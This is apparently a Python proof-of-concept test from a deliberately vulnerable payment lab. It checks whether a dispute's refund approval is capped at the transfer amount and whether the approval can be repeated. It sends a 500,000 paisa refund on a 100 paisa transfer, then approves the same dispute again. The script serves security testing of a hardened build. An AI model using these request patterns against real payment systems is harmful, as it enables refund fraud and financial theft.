"""V12: refund abuse (uncapped and repeatable refunds on a dispute).

Each check states an attack that SUCCEEDS on the vulnerable build. On the hardened build:
  - a refund above the transfer amount is refused by the amount cap (HTTP 400);
  - a dispute cannot be approved a second time (HTTP 400: it is no longer RECOMMENDED).
The dispute first goes through the normal workflow (an investigator recommends the refund).
"""
import sys

from common import Lab, json_of, login, require_server, transfer

TITLE = "Refund abuse: uncapped and repeatable refunds"


def run() -> int:
    require_server()
    lab = Lab("V12", TITLE)

    payer, _ = login(lab, "shazil", label="login-payer-shazil")
    investigator, _ = login(lab, "areeba", label="login-investigator-areeba")
    admin, _ = login(lab, "hamza", label="login-admin-hamza")

    tx = json_of(transfer(lab, payer, "rayyan", 100, "Payment for order", label="payer-sends-100-paisa"))
    dispute = json_of(lab.api(payer, "POST", "/api/disputes", "payer-opens-dispute-on-100-paisa",
                              json_body={"transaction_id": str((tx or {}).get("id", "")), "reason": "PoC refund"})) or {}
    dispute_id = dispute.get("id", "")
    rec = lab.api(investigator, "POST", f"/api/disputes/{dispute_id}/recommend", "investigator-recommends-refund",
                  json_body={"recommendation": "REFUND", "note": "PoC"})
    lab.check("control: the investigator recommends the refund (normal step)", rec.status_code == 200,
              f"status {rec.status_code}")

    over = lab.api(admin, "POST", f"/api/disputes/{dispute_id}/approve", "admin-approves-500000-refund",
                   json_body={"amount_paisa": 500_000})
    refunded = (json_of(over) or {}).get("refunded_amount_paisa")
    lab.check("a refund of 500000 paisa on a 100 paisa transfer is accepted (no cap)",
              over.status_code == 200 and refunded == 500_000,
              f"status {over.status_code}, detail {(json_of(over) or {}).get('detail', '')}, refunded {refunded}")

    # The normal, correct refund of the original 100 paisa (a control on both builds).
    first = lab.api(admin, "POST", f"/api/disputes/{dispute_id}/approve", "admin-approves-100-paisa-refund",
                    json_body={"amount_paisa": 100})
    lab.check("control: the refund of the original 100 paisa is accepted", first.status_code == 200,
              f"status {first.status_code}, detail {(json_of(first) or {}).get('detail', '')}")

    # The attack: approve the same dispute again.
    second = lab.api(admin, "POST", f"/api/disputes/{dispute_id}/approve", "same-dispute-approved-again")
    total = (json_of(second) or {}).get("refunded_amount_paisa")
    lab.check("the same dispute can be approved and refunded a second time",
              second.status_code == 200 and total is not None and total > 100,
              f"status {second.status_code}, detail {(json_of(second) or {}).get('detail', '')}, refunded total {total}")
    return lab.finish("Approval is not capped at the transfer amount and can be repeated on the same dispute.")


if __name__ == "__main__":
    sys.exit(run())